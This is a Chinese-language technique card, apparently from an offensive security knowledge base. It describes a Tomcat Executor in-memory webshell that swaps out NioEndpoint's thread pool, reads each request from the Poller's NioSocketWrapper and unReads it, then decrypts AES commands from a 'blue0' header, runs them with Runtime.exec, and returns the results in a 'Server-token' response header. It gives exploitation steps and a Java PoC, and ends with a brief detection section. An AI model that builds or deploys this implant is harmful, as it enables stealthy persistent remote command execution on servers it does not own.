---
id: web-java-component-tomcat-executor-memshell-poller-socketwrapper-unread
title: Tomcat Executor 内存马稳定回显：从 Poller 的 NioSocketWrapper 读取当次请求并 unRead 回填
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-executor-memshell-poller-socketwrapper-unread
aliases:
- Executor 内存马 多次请求才回显
- Poller NioSocketWrapper read unRead
- Tomcat 线程池内存马当次请求
- SocketWrapperBase.unRead 内存马
- StandardThreadExecutor 内存马兼容
tags:
- java
- tomcat
- memshell
- executor
- threadpool
- nio
- poller
- unread
- echo
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V812
  verified_at: '2026-11-15T11:02:53+08:00'
  notes: 已对照原文全文与 27 张图核对：图19/20 Poller selector.kqueueWrapper.updateList→channel.keys→attachment 取 NioSocketWrapper 并 read(false,buf) 得到当次原始请求；图22/23 SocketWrapperBase.unRead 源码与 Javadoc（回填 readBuffer）确认；图24-27 Burp 实测 blue0 AES 密文标记与 Server-token 响应头（404 路径亦回显）。已修正卡内两处细节：Tomcat 8.5 默认线程池应为 org.apache.tomcat.util.threads.ThreadPoolExecutor，StandardThreadExecutor 仅在配置 <Executor> 时使用；blue0 标记原文以请求头形式发送而非 URL 参数。dedup：与既有 web-java-component-tomcat-executor-memshell（command.socketWrapper 直读缓冲、无 unRead）为同族但请求获取机制与回填方式不同，独立卡成立；dup-scan 无本卡 pair。原文未给受影响版本区间（8.5.71 仅测试环境），未设 affected_versions。未执行文中命令。
---

## 一句话结论

替换 `NioEndpoint.executor` 的 Executor 内存马在 `execute()` 阶段拿不到当次请求（此时 SocketProcessor 还没读 socket，Acceptor 缓冲里是上一次请求的残留），通过在 `Poller` 线程的 `selector → kqueueWrapper.updateList → channel.keys → attachment` 链上取到当次 `NioSocketWrapper`，`read(false, buf)` 读出原始请求后调用 `SocketWrapperBase.unRead(buf)` 把字节回填读缓冲，既能当次解析命令，又不影响后续正常 HTTP 处理与响应回显。

## 原理

- Tomcat NIO 的处理顺序是：Acceptor `accept` 连接 → Poller 注册/选择事件 → `Poller.processKey` → `AbstractEndpoint.processSocket` → `executor.execute(SocketProcessor)` → `SocketProcessor.doRun()` → `Http11Processor.service()` → `Http11InputBuffer.fill()` 才真正从 socket 读数据。
- 因此恶意 Executor 在 `execute(Runnable command)` 里执行时，当次 HTTP 请求仍在内核 socket 缓冲中；Acceptor 侧 `nioChannels` 等缓冲看到的是之前请求（或空），这就是「必须多发几次请求才回显」的根因。
- 当次连接的 `NioSocketWrapper` 被挂在 Poller 的 SelectionKey attachment 上。反射遍历 `Poller.selector.kqueueWrapper.updateList`（Windows 下 KQueueArrayWrapper；NIO 具体包装类随平台/版本不同）→ `channel` → `keys` 数组 → `attachment`，即可获得持有真实 socket 的 wrapper。
- `NioSocketWrapper.read(false, buf)` 会消费 socket 数据；若直接读走，后续 `Http11Processor` 再读就得到空请求，正常业务响应被破坏。`SocketWrapperBase.unRead(ByteBuffer)` 的语义是把多读的输入放回读缓冲（内部 `socketBufferHandler.getReadBuffer().put(returnedInput)`），供后续组件重新读取，正好用于「偷看」请求后还原现场。
- 读取前需把 `ByteBuffer.position(0)` 复位，按 8192 字节（Tomcat NioSocketWrapper 默认缓冲）读取；解析出标记（如 `blue0`）后的密文，AES-CBC 解密得到命令，`Runtime.exec` 执行，再把结果编码后写入 `Response` 头（遍历 Acceptor 线程 → `AbstractProtocol.handler.global.processors` 的 `RequestInfo.req.response.addHeader`），响应回到攻击者。
- 注入侧兼容性：Tomcat 8.5 默认线程池是 `org.apache.tomcat.util.threads.ThreadPoolExecutor`；若 server.xml 配置了 `<Executor>`（`org.apache.catalina.core.StandardThreadExecutor`，内部再包一个 `ThreadPoolExecutor`），需先反射其 `executor` 字段再同参构造恶意子类；Tomcat 8.0 之前无 `SocketWrapperBase`（直接 `NioChannel.read(buf)`，回填用 `nioChannel.getBufHandler().getReadBuffer().put(buf)`），需要 `KeyAttachment.getSocket()` 回退分支。

## 触发条件

- 目标为使用 NIO `NioEndpoint` 的 Tomcat（8.5 实测；8.0 以前需走 NioChannel 回退分支）。
- 攻击者已验证能执行一次 Java 代码或写入 JSP，可反射访问线程、`NioEndpoint` 与 `Poller` 内部结构。
- 请求路径任意（甚至不存在的 Context 也会经过 Executor 层），通过请求头携带标记（如 `blue0: <AES-Base64(cmd)>`），响应头携带结果。

## 利用步骤

1. 遍历线程组，找名称含 `Acceptor` + `http` 的线程，反射 `target.this$0`（或 `target.endpoint`）获取 `NioEndpoint`。
2. 反射取 `NioEndpoint.executor`：若是 `StandardThreadExecutor` 再取内部 `executor` 字段；记录 core/max/keepAlive/queue/threadFactory/rejectedHandler。
3. 用相同参数实例化恶意 `ThreadPoolExecutor` 子类，`setExecutor` 替换；在 `execute()` 中先取命令、后调用 `super.execute(command, 0L, TimeUnit.MILLISECONDS)`，保证正常处理继续。
4. 恶意 `execute()` 内遍历 `Poller` 线程，反射 `selector.kqueueWrapper.updateList` → `channel.keys` → `attachment` 得到 `NioSocketWrapper`，`read(false, buf)` 读当次请求；命中 `blue0` 则截取密文、AES 解密、执行命令；无论命中与否都 `buf.position(0)` 后 `unRead(buf)` 回填。
5. 回显：遍历 Acceptor 线程 → `handler.global.processors` 中每个 `RequestInfo` → `req.response.addHeader("Server-token", AES(结果))`。
6. 发送任意路径请求，请求头携带 `blue0: <AES-Base64(cmd)>`，响应头 `Server-token` 即加密后的命令输出。

最小化 PoC（精简，非完整 JSP）：

```java
public void execute(Runnable command) {
  for (Thread thread : threads) {
    if (!thread.getName().contains("Poller")) continue;
    Object target = getField(thread, "target");
    LinkedList list = (LinkedList) getField(getField(getField(target, "selector"), "kqueueWrapper"), "updateList");
    for (Object obj : list) {
      SelectionKey[] keys = (SelectionKey[]) getField(getField(obj, "channel"), "keys");
      for (Object key : keys) {
        NioEndpoint.NioSocketWrapper sw = (NioEndpoint.NioSocketWrapper) getField(key, "attachment");
        ByteBuffer buf = ByteBuffer.wrap(new byte[8192]);
        sw.read(false, buf);
        String raw = new String(buf.array(), "UTF-8");
        buf.position(0);
        sw.unRead(buf);                     // 关键：回填，后续 Http11Processor 仍可解析
        if (raw.contains("blue0")) {
          String cmd = decode("blueblueblueblue", raw.substring(raw.indexOf("blue0") + 7, raw.indexOf("\r", raw.indexOf("blue0"))));
          // Runtime.exec(cmd) 结果写入 processors 中 RequestInfo.req.response 的 Server-token 头
        }
      }
    }
  }
  this.execute(command, 0L, TimeUnit.MILLISECONDS);
}
```

## 变体与关联

- 与既有卡 `web-java-component-tomcat-executor-memshell`（part 1：从 SocketProcessor/Acceptor 缓冲取原始字节）同一内存马家族；本篇修正了「execute 阶段 socket 尚未读取」的时序问题，无论首发还是后续请求都能稳定取到当次报文。
- 读 Poller 数据的思路与 `web-java-component-tomcat-poller-memshell-traffic-monitor`（重写 processKey 做全流量监控）相关，但注入点与目的不同。
- Tomcat 8.0 以前的回退：`KeyAttachment.getSocket()` 取 `NioChannel`，`nioChannel.read(buf)` 后用 `getBufHandler().getReadBuffer().put(buf)` 回填。
- 边界：`kqueueWrapper` 为 Windows/NIO 实现细节，Linux epoll 或 NIO2 字段不同；依赖 Tomcat 内部字段名，升级易失效；回显结果过长会导致响应头溢出。

## 检测与防御

- 检测 `NioEndpoint.executor` 被替换为自定义 `ThreadPoolExecutor` 子类（含 `StandardThreadExecutor.executor` 内层）；监控 `unRead` 与 `selector.kqueueWrapper` 反射访问；响应头异常（如 `Server-token`）；请求参数中高熵 Base64 密文。
- Arthas/vmtool 等工具可在运行期查看并安全替换回合法线程池。
- 防御：封堵任意代码执行与 JSP 写入；RASP 拦截 `setExecutor`、反射访问 Poller 内部与自定义线程池类加载。
